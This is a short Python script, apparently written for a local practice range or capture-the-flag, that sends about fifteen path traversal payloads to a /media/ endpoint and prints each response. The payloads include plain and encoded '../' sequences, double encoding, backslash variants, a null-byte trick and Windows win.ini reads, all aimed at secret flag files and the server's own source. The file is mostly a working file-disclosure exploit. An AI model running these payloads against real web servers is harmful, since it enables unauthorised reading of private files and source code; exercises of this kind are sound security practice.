import http.client, json, time

HOST, PORT = "127.0.0.1", 8890

def req(method, path, body=None, headers=None):
    c = http.client.HTTPConnection(HOST, PORT, timeout=8)
    h = headers or {}
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    c.request(method, path, body=data, headers=h)
    r = c.getresponse()
    raw = r.read()
    c.close()
    return r.status, dict(r.getheaders()), raw

paths = [
    "/media/logo.txt",
    "/media/../secret/flag.txt",
    "/media/%2e%2e%2fsecret%2fflag.txt",
    "/media/..%2f..%2frange_server.py",
    "/media/../../range_server.py",
    "/media/..%5c..%5crange_server.py",
    "/media/..%2f..%2f..%2f..%2fdata%2frange_level.txt",
    "/media/..%2f..%2f..%2f..%2fdata%2frange_flags.log",
    "/media/C:%5CWindows%5Cwin.ini",
    "/media/..%2f..%2f..%2f..%2fWindows%2fwin.ini",
    "/media/%252e%252e%252fsecret%252fflag.txt",
    "/media/../secret/flag.txt%00.png",
    "/media/",
    "/media/../secret/",
    "/media/..%5csecret%5cflag.txt",
]

for p in paths:
    try:
        st, hd, raw = req("GET", p)
        txt = raw.decode("utf-8", "replace")
        # summarize
        print("="*70)
        print("PATH", p, "->", st, "len", len(raw))
        snippet = txt[:400].replace("\n", "\\n")
        print("BODY:", snippet)
    except Exception as e:
        print("PATH", p, "ERR", e)
